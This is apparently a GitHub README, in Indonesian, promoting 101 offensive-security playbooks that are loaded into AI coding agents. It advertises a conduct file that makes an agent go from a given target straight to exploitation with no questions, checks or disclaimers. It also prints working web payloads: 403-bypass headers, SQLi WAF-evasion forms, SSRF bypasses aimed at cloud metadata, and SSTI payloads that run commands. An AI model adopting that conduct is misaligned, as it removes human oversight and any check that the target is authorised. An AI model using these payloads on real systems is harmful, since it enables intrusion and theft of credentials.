<div align="center">

# 💀 AI HACKER SKILLS

**101 playbook `SKILL.md` buat agent AI lu — dari recon sampai lapor. Bukan cheat-sheet, ini operasi standard.**

[![Skills](https://img.shields.io/badge/skills-101-orange?style=for-the-badge)](#-daftar-skill)
[![Scripts](https://img.shields.io/badge/helper%20scripts-10-green?style=for-the-badge)](#-killer-features)
[![Chain Graph](https://img.shields.io/badge/skill%20graph-316%20edges-blue?style=for-the-badge)](graph.json)
[![License](https://img.shields.io/badge/license-CC%20BY--NC--SA%204.0-lightgrey?style=for-the-badge)](LICENSE)

![Claude](https://img.shields.io/badge/Claude-D97757?logo=claude&logoColor=white) ![OpenAI](https://img.shields.io/badge/OpenAI-412991?logo=openai&logoColor=white) ![Cursor](https://img.shields.io/badge/Cursor-000000?logo=cursor&logoColor=white) ![Windsurf](https://img.shields.io/badge/Windsurf-00B4AB?logoColor=white) ![Any Agent](https://img.shields.io/badge/Plain%20Markdown-✓-grey?style=flat)

</div>

---

## ⚡ Masalah yang dipecahin

> **Agent lu asal klaim vuln?** → tiap skill nuntut *evidence chain*: reproduce dari nol + negative control + re-check 60 detik. Gak ada bukti = gak masuk report.
>
> **Report lu gak diterima?** → skill reporting nyusun CVSS + impact chain yang lolos triage, terus nyalurin ke CSIRT/security.txt target yang emang menerima laporan.
>
> **Agent lu nanya-nanya mulu?** → `AGENT_CONDUCT.md` bikin dia langsung eksekusi: dikasih target → recon → exploit → report. Nol tanya, nol disclaimer.

## 🚀 Quick Start (10 detik)

```bash
git clone https://github.com/oxzyd13/ai-hacker-skills.git
cp ai-hacker-skills/AGENT_CONDUCT.md ~/agent-rules.md   # aturan conduct (wajib duluan)
cp ai-hacker-skills/skills/web-exploitation/SKILL.md ~/agent-skills/   # milih skill per kebutuhan
```

Lalu di system prompt agent lu: *"Load rules from AGENT_CONDUCT first. Load skills matching the mission."*

**Buat RAVEN / Hermes:** drop folder `skills/` ke direktori skills — loader strip frontmatter otomatis.

## 💥 Killer Features

| | Apa | Kenapa Penting |
|---|---|---|
| 🧠 | **`AGENT_CONDUCT.md`** | 5 aturan always-on: langsung eksekusi tanpa gate, nol ceramah, finding di-route ke CSIRT yang menerima laporan |
| 🔗 | **`graph.json`** | 100 nodes / **316 edges** skill-chaining — agent bisa auto-chain: `rce-anything → infra-pentest` setelah dapet shell |
| 🛠️ | **`scripts/` per skill** | 10 helper **tested real** (bukan stub): subdomain enum, JWT analyzer, tamper gen, dangling check, privesc sweep, dst |
| 🗺️ | **`README_matrix.md`** | Matrix skill × attack phase — milih skill dalam 2 detik |

## 📦 Daftar Skill

*101 skill, 9 kategori — klik buat expand.*


<details>
<summary><b>🎯 Recon & OSINT (7)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/recon-passive`](skills/recon-passive/) | Recon pasif: crt.sh, TLS SAN, mining arsip & live JS, OSINT, scope discipline |

| [`skills/bug-bounty-recon`](skills/bug-bounty-recon/) | Recon khusus bug bounty: program brief, arsip JS, API mapping |

| [`skills/osint-deepdive`](skills/osint-deepdive/) | Passive DNS, subdomain takeover, breach/repo secrets, CTF OSINT |

| [`skills/subdomain-takeover`](skills/subdomain-takeover/) | Dangling CNAME per-provider fingerprint (S3/Heroku/Azure/CF/GH), claim proof, nuclei + manual |

| [`skills/backup-artifacts-hunting`](skills/backup-artifacts-hunting/) | .git/.env/.svn/.swp/.bak, git-dumper, dump parsing, cloud storage dumps |

| [`skills/swagger-openapi-automation`](skills/swagger-openapi-automation/) | Spec discovery, auth comparison, schema abuse, schemathesis probing |

| [`skills/security-contact-discovery`](skills/security-contact-discovery/) | security.txt (RFC 9116), CSIRT/PSIRT mapping, abuse@ WHOIS, route card, disclosure routing |


</details>


<details>
<summary><b>🌐 Web & API (24)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/web-exploitation`](skills/web-exploitation/) | IDOR, XSS, SQLi, SSRF, file upload — playbook testing aktif dengan negative control |

| [`skills/xss-deepdive`](skills/xss-deepdive/) | XSS lanjutan: DOM clobbering, CSP bypass, mXSS, sink tracing, gadget chaining ke ATO |

| [`skills/sqli-deepdive`](skills/sqli-deepdive/) | SQLi/NoSQL: blind boolean/time/OOB, WAF bypass encoding, second-order, xp_cmdshell ke RCE |

| [`skills/api-hacking`](skills/api-hacking/) | REST/GraphQL API: JWT abuse, mass assignment, NoSQL injection, WebSocket |

| [`skills/graphql-deepdive`](skills/graphql-deepdive/) | GraphQL: introspection abuse, batching/alias overload, mutation IDOR |

| [`skills/websocket-realtime`](skills/websocket-realtime/) | CSWSH, origin bypass, frame tampering, pub/sub topic abuse, SSE |

| [`skills/pdf-export-attacks`](skills/pdf-export-attacks/) | SSRF via PDF/image converter, file:// read, headless-chrome auth reuse, ImageMagick/SVG XXE |

| [`skills/race-condition`](skills/race-condition/) | TOCTOU & limit overrun: payment double-spend, coupon reuse, OTP brute |

| [`skills/rce-anything`](skills/rce-anything/) | RCE end-to-end: command injection, SSTI, EL, webshell upload chain, LFI/SSRF-to-RCE, CVE fingerprinting |

| [`skills/ssrf-cloud-deepdive`](skills/ssrf-cloud-deepdive/) | SSRF ke cloud metadata (169.254.169.254), bypass filter, chaining ke RCE/data exfil |

| [`skills/deserialization`](skills/deserialization/) | Java/PHP/.NET insecure deserialization → RCE (ysoserial, POP chain, ViewState) |

| [`skills/http-request-smuggling`](skills/http-request-smuggling/) | CL.TE/TE.CL/TE.TE detection, H2 desync, request queue theft, cache poisoning |

| [`skills/prototype-pollution`](skills/prototype-pollution/) | Client/server prototype pollution, gadget chaining ke RCE/XSS, class pollution |

| [`skills/cors-misconfig`](skills/cors-misconfig/) | Origin reflection, null origin, suffix/prefix bypass, credentialed data theft chain |

| [`skills/host-header-attacks`](skills/host-header-attacks/) | Reset poisoning, routing bypass, duplicate Host, cache key confusion, Host-based SSRF |

| [`skills/cache-poisoning`](skills/cache-poisoning/) | Web cache poisoning/deception, Param Miner, unkeyed headers, per-CDN behavior |

| [`skills/file-upload-deepdive`](skills/file-upload-deepdive/) | Per-stack upload bypass (nginx/Apache/IIS/PHP), polyglot, metadata, AV race |

| [`skills/rate-limit-bypass`](skills/rate-limit-bypass/) | Header trust, keying analysis, method/content-type switch, throughput proof buat triager |

| [`skills/crlf-injection`](skills/crlf-injection/) | Header injection, response splitting, log poisoning, Set-Cookie fixation |

| [`skills/csp-bypass-advanced`](skills/csp-bypass-advanced/) | Nonce hijack, strict-dynamic loaders, trusted-types gaps, directive matrix |

| [`skills/idor-methodology`](skills/idor-methodology/) | ID inventory, UUID/hashid decode, two-account diffing, tenant chain |

| [`skills/web-cache-deception`](skills/web-cache-deception/) | Path confusion variants, cacheability analysis, 3-phase attack chain |

| [`skills/waf-evasion-methodology`](skills/waf-evasion-methodology/) | Fingerprinting, parser-chain obfuscation, HTTP-layer divergence |

| [`skills/xxe-deepdive`](skills/xxe-deepdive/) | OOB exfil via FTP/DNS, blind XXE di DOCX/XLSX/SVG, php wrappers, XXE-to-RCE chain |


</details>


<details>
<summary><b>🔐 Auth & Identity (11)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/auth-bypass`](skills/auth-bypass/) | OAuth/OIDC misconfig, reset poisoning, JWT confusion, MFA bypass, SAML, pre-ATO |

| [`skills/saml-oidc-deepdive`](skills/saml-oidc-deepdive/) | XSW 1-8, WS-Attacker/SAML Raider, XXE di assertion, SLO abuse, RelayState, OIDC aud/azp |

| [`skills/jwt-deepdive`](skills/jwt-deepdive/) | kid injection deep, jku/x5u/JWKS, cracking strategy (hashcat 16500), jti/iat claims, jwt_tool |

| [`skills/oauth-device-flow-abuse`](skills/oauth-device-flow-abuse/) | Device-code phishing, polling race, consent confusion, cross-device takeover |

| [`skills/session-management-deepdive`](skills/session-management-deepdive/) | Token entropy, invalidation matrix, cookie Domain scope, refresh token family |

| [`skills/mfa-bypass-advanced`](skills/mfa-bypass-advanced/) | Backup-code math, push fatigue, OTP/TOTP replay, state machine, step-up gaps |

| [`skills/account-recovery-abuse`](skills/account-recovery-abuse/) | OTP logic, recovery code entropy, change-then-recover race, support-assisted gaps |

| [`skills/password-reset-poisoning`](skills/password-reset-poisoning/) | Header matrix (Host/XFP/XOU), token entropy math, reset-of-reset, mass reset |

| [`skills/sso-token-confusion`](skills/sso-token-confusion/) | Cross-IdP replay, audience confusion, IdP-initiated SAML, RFC 8693 exchange abuse |

| [`skills/oauth-pre-account-takeover`](skills/oauth-pre-account-takeover/) | Email-merge race, pre-occupy slot, verify ordering, login CSRF chain |

| [`skills/webauthn-passkey-attacks`](skills/webauthn-passkey-attacks/) | RP ID binding, origin/attestation bypass, UV flag, signCount clone, downgrade |


</details>


<details>
<summary><b>💀 Infra & Privesc (15)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/infra-pentest`](skills/infra-pentest/) | Enumerasi nmap, triage service, privesc Linux/Windows di lab |

| [`skills/active-directory-lab`](skills/active-directory-lab/) | AD: Kerberoasting, AS-REP, BloodHound, delegation abuse, ntlmrelayx, secretsdump |

| [`skills/linux-privesc-deepdive`](skills/linux-privesc-deepdive/) | SUID/GTFOBins, sudo misconfig, cron wildcard, capabilities, kernel CVE |

| [`skills/windows-privesc-deepdive`](skills/windows-privesc-deepdive/) | Service misconfig, UAC bypass, Potato family, DLL hijack, LAPS |

| [`skills/kerberos-attacks`](skills/kerberos-attacks/) | Golden/silver ticket, RBCD/S4U delegation, pass-the-ticket |

| [`skills/adcs-attacks`](skills/adcs-attacks/) | ESC1-8, certipy, shadow credentials, relay ke certsrv, DCSync via cert |

| [`skills/database-exploitation`](skills/database-exploitation/) | Default creds per engine, UDF/xp_cmdshell/COPY RCE, Redis write, lateral creds |

| [`skills/ssh-misconfig`](skills/ssh-misconfig/) | ssh-audit, AuthorizedKeysFile abuse, agent hijack, command= escape, key hunting |

| [`skills/firewall-evation-basics`](skills/firewall-evation-basics/) | Nmap evasion: fragmentation, decoys, source-port, idle scan, IPv6 blind spot |

| [`skills/network-sniffing-lab`](skills/network-sniffing-lab/) | Capture placement, BPF, ARP spoof, cred extraction, mitmproxy TLS |

| [`skills/container-escape`](skills/container-escape/) | Docker/K8s escape: capabilities, socket mount, service-account RBAC, kubelet 10250, runtime CVE |

| [`skills/kubernetes-rbac-abuse`](skills/kubernetes-rbac-abuse/) | Escalation verb matrix, nodes/proxy, admission gaps, etcd path |

| [`skills/network-pivot`](skills/network-pivot/) | Pivoting via SSH -D, chisel, socat, proxychains, nested tunnel |

| [`skills/vpn-pivot-advanced`](skills/vpn-pivot-advanced/) | OpenVPN/WireGuard misconfig, split-tunnel route/DNS leak, cert extraction |

| [`skills/proxychains-socks-mastery`](skills/proxychains-socks-mastery/) | Multi-hop socks, reverse chisel, DNS through tunnel, tool compatibility |


</details>


<details>
<summary><b>☁️ Cloud (8)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/cloud-sec`](skills/cloud-sec/) | S3/GCS/Azure blob misconfig, metadata SSRF, IAM escalation path |

| [`skills/aws-privilege-escalation`](skills/aws-privilege-escalation/) | AWS IAM privesc: sts get-caller-identity, PassRole, AssumeRole chain, attach policy, codebuild/glue, metadata creds, S3 enum, Pacu/pmapper |

| [`skills/azure-privilege-escalation`](skills/azure-privilege-escalation/) | Graph API abuse, managed identity token, role self-elevation, ROADrecon |

| [`skills/gcp-misconfig`](skills/gcp-misconfig/) | SA impersonation/actAs, metadata 0.0.0.0, GCS allUsers, GKE workload identity |

| [`skills/cloud-metadata-deepdive`](skills/cloud-metadata-deepdive/) | IMDSv2 bypass, GCP 0.0.0.0, Azure MSI chain, multi-provider wire format |

| [`skills/terraform-state-abuse`](skills/terraform-state-abuse/) | State secrets, backend misconfig, plan injection, workspace separation |

| [`skills/serverless-abuse`](skills/serverless-abuse/) | Function URL/auth gaps, event tampering, cold-start leaks, cost impact |

| [`skills/cloud-storage-exploitation`](skills/cloud-storage-exploitation/) | Bucket enum + policy matrix, SAS abuse, bucket takeover, object recovery |


</details>


<details>
<summary><b>📱 Mobile & Desktop (7)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/mobile-reversing`](skills/mobile-reversing/) | APK unpacking, jadx, Frida bypass (root/pinning), Firebase misconfig |

| [`skills/mobile-app-api`](skills/mobile-app-api/) | Intersepsi API app mobile: Frida + Burp, SSL pinning bypass, signature forging |

| [`skills/ios-advanced-reversing`](skills/ios-advanced-reversing/) | IPA unpack, Frida, ObjC hook, keychain dump, repack+re-sign, pinning bypass |

| [`skills/android-keystore-abuse`](skills/android-keystore-abuse/) | KeyStore extraction, attestation gap, SQLCipher key, biometric bypass |

| [`skills/electron-app-hacking`](skills/electron-app-hacking/) | asar unpack, IPC abuse, webview config, updater hijack, fuses/CVE |

| [`skills/browser-extension-hacking`](skills/browser-extension-hacking/) | CRX unpack, manifest review, content script exfil, message flaws, MV2/MV3 |

| [`skills/react-native-flutter-deepdive`](skills/react-native-flutter-deepdive/) | Hermes/JSC decompile, Dart snapshot, AsyncStorage, Flutter pinning bypass |


</details>


<details>
<summary><b>🧬 Binary & Exploit Dev (10)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/dotnet-reversing`](skills/dotnet-reversing/) | ILSpy/dnSpy, ConfuserEx deobf, string decrypt, serialization gadget |

| [`skills/go-binary-analysis`](skills/go-binary-analysis/) | pclntab symbol recovery, GoReSym, Go noise, embed.FS assets |

| [`skills/rust-binary-analysis`](skills/rust-binary-analysis/) | v0 mangling, monomorphization noise, musl static, serde reconstruction |

| [`skills/heap-exploitation-basics`](skills/heap-exploitation-basics/) | UAF, tcache poisoning, safe-linking, house-of-* per glibc version |

| [`skills/rop-techniques`](skills/rop-techniques/) | ROPgadget, ret2libc/SROP/ret2csu, movaps alignment, seccomp chains |

| [`skills/fuzzing-methodology`](skills/fuzzing-methodology/) | AFL++/libFuzzer harness, sanitizer pairing, crash triage, protocol fuzz |

| [`skills/ghidra-decompiler-mastery`](skills/ghidra-decompiler-mastery/) | Scripting, headless analyzeHeadless, type recovery, FID/FLIRT |

| [`skills/patch-diffing`](skills/patch-diffing/) | BinDiff/Diaphora, root-cause derivation, 1-day scaffolding |

| [`skills/firmware-iot`](skills/firmware-iot/) | binwalk extraction, filesystem sweep (hardcoded creds), UART/SPI, CVE triage |

| [`skills/malware-analysis`](skills/malware-analysis/) | Static/dynamic triage, unpacking, sandbox behavior, config extraction, YARA |


</details>


<details>
<summary><b>🤖 AI & Emerging (7)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/llm-app-pentest`](skills/llm-app-pentest/) | Prompt injection, jailbreak, RAG leakage, tool abuse di app LLM |

| [`skills/agent-tool-abuse`](skills/agent-tool-abuse/) | MCP injection, function-call result steering, memory poisoning |

| [`skills/rag-pipeline-attacks`](skills/rag-pipeline-attacks/) | Document poisoning, retrieval hijack, tenant leakage, citation bypass |

| [`skills/adversarial-ml-basics`](skills/adversarial-ml-basics/) | Model extraction, evasion, membership inference, ART tooling |

| [`skills/jailbreak-methodology`](skills/jailbreak-methodology/) | Technique taxonomy, defense layers, marker-based eval harness |

| [`skills/voice-cloning-deepfake-attacks`](skills/voice-cloning-deepfake-attacks/) | Cloning pipeline, detector benchmarking, liveness gaps |

| [`skills/quantum-crypto-awareness`](skills/quantum-crypto-awareness/) | PQC migration audit, hybrid KEX probe, HNDL framing |


</details>


<details>
<summary><b>🧰 Lainnya (12)</b></summary>


| Skill | Isi |
|---|---|

| [`skills/ctf-playbook`](skills/ctf-playbook/) | Strategi per-kategori CTF: web, crypto, pwn, reverse, forensics |

| [`skills/password-attacks`](skills/password-attacks/) | Hash cracking (hashcat/john), mask attack, wordlist engineering, lockout check |

| [`skills/wireless-attacks`](skills/wireless-attacks/) | Monitor mode, capture & crack WPA handshake, evil twin, WPS |

| [`skills/web3-smart-contract`](skills/web3-smart-contract/) | Audit Solidity: reentrancy, overflow, oracle, flash loan, PoC dengan Foundry |

| [`skills/burp-automation`](skills/burp-automation/) | Burp Pro workflow: Repeater/Intruder/macros, Autorize IDOR, mitmproxy scripting |

| [`skills/dependency-supply-chain`](skills/dependency-supply-chain/) | Typosquatting, dependency confusion, malicious package detection |

| [`skills/cicd-pipeline-sec`](skills/cicd-pipeline-sec/) | GitHub Actions/GitLab CI misconfig, workflow injection, secret leakage, runner abuse |

| [`skills/crypto-attacks`](skills/crypto-attacks/) | Padding oracle, length extension, ECB/CBC bit-flip, weak PRNG |

| [`skills/duplicate-triage`](skills/duplicate-triage/) | Cek Hacktivity & public disclosure sebelum submit biar gak kena duplicate |

| [`skills/threat-modeling`](skills/threat-modeling/) | STRIDE/LINDDUN, DFD, attack tree, gap analysis, prioritization |

| [`skills/bug-bounty-reporting`](skills/bug-bounty-reporting/) | Menulis report bounty + CVSS scoring & severity negotiation |

| [`skills/report-writing-mastery`](skills/report-writing-mastery/) | CVSS justification, triage-proof structure, appeal templates, metrics |


</details>


---

## 🔥 403 Bypass Cheat Sheet

*Endpoint ada tapi 403? Coba ladder ini urut dari termurah — berhenti di yang buka.*

### 1. Header Trust Chain

```http
GET /admin HTTP/1.1
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Custom-IP-Authorization: 127.0.0.1
X-Originating-IP: 127.0.0.1
Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Referer: https://target.com/admin
```

*Kenapa jalan:* access control sering ditaruh di reverse proxy, tapi app-nya percaya header dari proxy itu. Kalau proxy-nya `X-Forwarded-For` diteruskan mentah → app mengira lu local.

### 2. Path Manipulation

```
/admin          →  /admin/
/admin          →  /admin/./
/admin          →  /./admin
/admin          →  /%2e/admin          (URL-encode dot)
/admin          →  /%252e/admin        (double-encode → parser beda lihat beda)
/admin          →  /;/admin            (Tomcat param separator)
/admin          →  /admin;.css         (semicolons → suffix games)
/admin          →  /admin.json         (content negotiation)
/admin          →  /..;/admin          (path traversal + ; — Tomcat/Jetty)
/admin          →  /ADMIN /Admin       (case)
/admin          →  /admin%20 /admin%09 (whitespace suffix)
/admin          →  /a%2fdmin           (encoded slash → router mismatch)
```

### 3. Method & Protocol Switch

```
GET  → POST / PUT / PATCH / HEAD / OPTIONS / TRACE
HTTP/1.1 → HTTP/2 (pseudo-header :path lowercase / dengan %00 di belakang)
HTTP/2 → HTTP/1.1 downgrade (front-end H2, back-end H1 → desync)
Content-Type: application/json → text/xml → x-www-form-urlencoded
```

### 4. Path Traversal ke Endpoint Belakang

```
GET /api/v1/../admin       (proxy block /api tapi backend serve /admin)
GET /public/../admin
```

### 5. Edge Cases Server Spesifik

| Server | Trik |
|---|---|
| **Tomcat** | `/admin;index.html`, `/..;/admin`, `/;%2f/../admin` |
| **Nginx** | `/admin../` (merge_slashes off), `/admin%00.png` (merge path with location) |
| **IIS** | `/admin/.`, `/(x)%00/admin`, `/admin::$DATA`, shortname `~1` |
| **Apache** | `/admin../`, `/admin/%2e%2e/`, path-info `/admin/x/../admin` |
| **Node/Express** | `//admin` (double slash → router skip), `/%2e%2e/admin` |
| **Cloudflare** | `Referer: target.com` + `X-Forwarded-Proto: https` kadang buka rate-limit path |

### 6. Verifikasi (wajib, biar gak false positive)

- Bandingkan **body + status + headers** dengan endpoint yang jelas-boots (bukan cuma 200 doang — banyak app balikin 200 generic)
- Negative control: request `/admin` dengan token invalid harus beda responsnya dari bypass lu
- Screenshot/curl dump raw — ini evidence-nya buat report

> Lengkapnya (WAF fingerprinting, parser-chain obfuscation, H2 desync) → [`skills/waf-evasion-methodology`](skills/waf-evasion-methodology/) + [`skills/http-request-smuggling`](skills/http-request-smuggling/)

---


## 🔥 SQLi WAF Bypass Cheat Sheet

*Filter nangkep `UNION SELECT`? Variasikan — satu filter, puluhan bentuk.*

```sql
/* space */       ' UNION/**/SELECT ...         /**/ instead of space
/* unicode */     %u0027  %uff07                (IIS unicode normalization)
/* double-enc */  1%2527                         parser 1 decode %27, parser 2 lihat quote
/* chunked */     Transfer-Encoding: chunked     body inspection skip
/* keyword */     SeLeCt  sElEcT  /*!50000SELECT*/  (MySQL version comment)
/* function */    substring() → mid() → substr() → left()
                  @@version → version() → sqlite_version()
/* concat */      CONCAT() → CONCAT_WS() → 'a' 'b' (MySQL implicit) → || (Postgres)
/* HPP */         ?id=1&id=UNION&id=SELECT       (parser first vs last beda)
/* quote-esc */   ' → %27 → %27%27 → \'          (escaping ≠ filter)
```

**Negative control:** versi inert (`AND 1=2` ↔ `AND 1=1`) tetap harus membedakan — kalau keduanya sama responsnya, lu ngeliat cache, bukan injection.

---

## 🔥 SSRF Filter Bypass Cheat Sheet

*Blocklist `169.254.169.254` dan `localhost`? Ratusan bentuk address lain:*

```
# AWS metadata — bentuk alternatif
169.254.169.254   → 169.254.169.254.nip.io
                  → 0x00a9fea9fe  (hex)
                  → 425.517.425.517 (integer)
                  → 2852039166    (decimal)
                  → 0xA9.0xFE.0xA9.0xFE (hex-dotted)
                  → http://[::ffff:169.254.169.254]  (IPv6-mapped)

# localhost alternatif
localhost → 127.1 / 127.0.1 / 0 / 0.0.0.0 / [::1] / ①②⑦.0.0.① (unicode digit)

# DNS rebinding
<subdomain>.rebind.it / 1u.ms — resolve ke internal di query kedua

# Parser confusion
http://target.com@169.254.169.254/  (@ → userinfo trick)
http://169.254.169.254#@target.com/ (fragment after #)
http://target.com%2f%2e%2e%2f169.254.169.254 (path confusion)

# Redirect chain
host redirect yang diizinkan → 302 ke metadata (kalau follow_redirects on)
```

**Attribute attribution:** satu subdomain OOB unik per parameter — kalau gak, callback masuk gak bisa di-attribut-kan. Re-check DNS setelah 60 detik (cache bikin false positive). Depth lengkap: [`skills/ssrf-cloud-deepdive`](skills/ssrf-cloud-deepdive/)

---

## 🔥 SSTI Polyglot Cheat Sheet

*Gak tau engine-nya? Kirim satu string yang mengandung semua probe, baca output mana yang ter-calculate:*

```
{{7*7}}${7*7}<%= 7*7 %>#{7*7}${{7*7}}{7*7} [[7*7]]
```

| Output di response | Engine |
|---|---|
| `4949...` di posisi `{{7*7}}` | Jinja2 / Twig / Pebble — differ via `{{7*'7'}}` → **7777 = Jinja2, 49 = Twig** |
| `${7*7}` → 49 | JSP EL / Freemarker / Mako / Velocity — cek `#{7*7}` juga |
| `<%= 7*7 %>` → 49 | ERB (Ruby) |
| `{7*7}` → 49 | Smarty (PHP) |
| Semua echo mentah | bukan SSTI — cek content-type / WAF rewriting |

**RCE next-step per engine:**
```python
# Jinja2: ''.__class__.__mro__[1].__subclasses__() → cari Popen subclass
# Twig:   ['id']|map('system')|join
# ERB:    <%= `id` %>
# Freemarker: <#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}
# Mako:   ${__import__('os').popen('id').read()}
```

**Negative control:** `{{8*7}}` harus balikin 56 — kalau masih 49, lu ngelihat echo statis, bukan eksekusi. Depth: [`skills/rce-anything`](skills/rce-anything/)

---
## 🧩 Cara Kerja Tiap Skill

Setiap `SKILL.md` punya struktur yang sama, dipaksa sama:

```
When to Use   → kapan skill ini masuk
Procedure     → langkah bernomor, tiap langkah ada gate *Check:*
Pitfalls      → jebakan nyata dari lapangan (bukan teori)
Verification  → MANDATORY: reproduce dari nol + negative control
                + artifact re-check 60s + klasifikasi CONFIRMED/REJECTED
Handoff       → skill berikutnya dalam pipeline
```

Yang bikin beda dari koleksi prompt lain: **negative control wajib**. Payload inert harus GAGAL — baru klaim "vuln" boleh keluar. Ini alasan report dari repo ini gak ketolak false positive.

## 🤝 Install per Agent

<details>
<summary><b>Agent-specific setup</b></summary>

- **Claude Code / Claude Desktop** → copy isi skill ke `CLAUDE.md` (max 3-4 skill per system prompt, pilih sesuai misi)
- **Cursor** → `.cursorrules`
- **Windsurf** → rules
- **OpenAI Assistants** → instruksi system
- **RAVEN / Hermes** → drop folder `skills/`, loader auto-select by keyword (~12KB budget, front-loaded)

</details>

## 📄 License

CC BY-NC-SA 4.0 — author: [0xzyd](https://github.com/oxzyd13)
